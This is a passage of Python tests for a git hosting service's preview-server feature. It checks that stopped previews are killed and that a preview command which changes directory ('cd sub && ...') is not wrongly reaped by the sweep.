        stop(second_user, published, started["id"])
        time.sleep(0.5)
        assert not os.path.exists(f"/proc/{pid}") or \
            open(f"/proc/{pid}/stat").read().split(")")[-1].split()[0] == "Z"
        assert not preview._accepting(started["port"])


def test_a_start_command_that_changes_directory_is_not_reaped(user, previewable):
    """Pre-existing bug the start_time check also fixes: `cd sub && ...` moved
    the shell's cwd, the old cwd comparison said "gone", and a healthy server
    was reaped at the first sweep after the boot window."""
    from gatekeep import gitcmd
    gd = gitcmd.repo_path(previewable["owner"], previewable["name"])
    import subprocess, tempfile
    with tempfile.TemporaryDirectory() as tmp:
        subprocess.run(["git", "clone", "-q", str(gd), tmp], check=True)
        os.makedirs(f"{tmp}/sub", exist_ok=True)
        open(f"{tmp}/sub/index.html", "w").write("<h1>sub</h1>")
        subprocess.run(["git", "-C", tmp, "add", "."], check=True)
        subprocess.run(["git", "-C", tmp, "-c", "user.name=t", "-c", "user.email=t@t",
                        "commit", "-q", "-m", "sub"], check=True)
        subprocess.run(["git", "-C", tmp, "push", "-q", "origin", "HEAD"], check=True)
    user.put(f"/api/repos/{previewable['owner']}/{previewable['name']}/preview-cmd",
             json={"preview_cmd": f"cd sub && {SERVE}"})
    started = start(user, previewable)
    try:
        got = wait_running(user, previewable, started["id"])
        assert got["status"] == "running", got
        for _ in range(3):
            preview.sweep()
        with cursor() as conn:
            assert preview.get(conn, started["id"])["status"] == "running"
        assert b"<h1>sub</h1>" in user.get(f"/preview/{started['id']}/").content
    finally:
        stop(user, previewable, started["id"])
